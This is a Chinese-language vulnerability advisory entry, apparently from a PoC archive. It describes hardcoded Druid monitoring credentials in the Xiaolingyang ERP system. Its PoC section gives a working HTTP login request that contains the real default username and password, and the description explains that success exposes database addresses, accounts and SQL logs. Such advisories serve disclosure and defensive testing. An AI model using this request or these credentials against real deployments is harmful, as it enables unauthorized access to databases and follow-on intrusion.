---
title: 小羚羊ERP系统存在硬编码 Druid 监控账号密码漏洞
cve: ''
severity: 高危
type: 弱口令
vendor: apache
product: ''
published: '2026-10-12'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2026-11820.html
biupoc_url: https://poc.biu.life/ti/DWmNdaPrnQYYK9W75qtRGmPQI1IYjWFF2iOqXqxKrrZ581iRF2BcqwC4Sp1GvfeD1KtzTwY_PlTh-SIOn58x1ePkMYO1Nf37hN1MixjAyUmtbd48zK0VphODwg
references:
- https://www.ddpoc.com/DVB-2026-11820.html
---

# 小羚羊ERP系统存在硬编码 Druid 监控账号密码漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DWmNdaPrnQYYK9W75qtRGmPQI1IYjWFF2iOqXqxKrrZ581iRF2BcqwC4Sp1GvfeD1KtzTwY_PlTh-SIOn58x1ePkMYO1Nf37hN1MixjAyUmtbd48zK0VphODwg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：弱口令
- **收录日期**：2026-10-12
- **PoC 状态**：Public

## 描述

上海小羚羊软件股份有限公司小羚羊ERP系统源码层面硬编码 Druid 监控模块登录凭据，外网部署的多个站点均沿用该固定账号密码。远程攻击者可构造登录请求访问Druid 监控登录接口进行登录，登录成功之后能够查看 MySQL 数据源地址、数据库账号、连接池状态信息以及完整的 SQL执行监控记录。攻击者通过收集上述数据库敏感信息，可据此针对性开展后续渗透，获取更多业务数据。

## PoC

```http
POST /xlyEntry/druid/submitLogin HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded

loginUsername=xly&loginPassword=666666
```

独立文件：[`pocs/2026/2026_小羚羊erp系统存在硬编码-druid-监控账号密码漏洞.http`](../../pocs/2026/2026_小羚羊erp系统存在硬编码-druid-监控账号密码漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2026-11820.html
